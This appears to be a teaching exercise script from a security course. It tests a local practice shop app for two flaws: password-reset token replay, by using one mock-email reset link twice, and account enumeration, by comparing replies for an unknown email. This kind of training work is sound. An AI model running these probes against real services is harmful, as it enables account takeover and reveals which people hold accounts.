// Day 4 · Break it: use one password-reset link twice, and ask about an email that doesn't exist.
// Usage: npm run attack:day04-reset-twice
import { start } from "./lib";
import { request } from "../checks/lib/http";
import { mockGet } from "../checks/lib/mocks";

async function main() {
  start("Day 4 · Reset links and account enumeration");
  const email = "reset@vibekart.test";
  await request("/api/auth/forgot-password", { method: "POST", body: { email } });
  await new Promise((r) => setTimeout(r, 1500));
  const inbox = await mockGet(`/email?to=${email}`);
  const token = inbox.messages.at(-1)?.text.match(/token=([\w-]+)/)?.[1];
  if (!token) return console.log("No reset email arrived. Is npm run mocks running?");
  for (const attempt of [1, 2]) {
    const reply = await request("/api/auth/reset-password", { method: "POST", body: { token, password: "Reset@123" } });
    console.log(`Using the same link, attempt ${attempt}: status ${reply.status} ${reply.text}`);
  }
  const unknown = await request("/api/auth/forgot-password", { method: "POST", body: { email: "nobody@vibekart.test" } });
  console.log(`\nForgot password for an unknown email: status ${unknown.status} ${unknown.text}`);
  console.log("If the answer differs from a real email's, anyone can test which emails have accounts.");
  process.exit(0);
}

main();
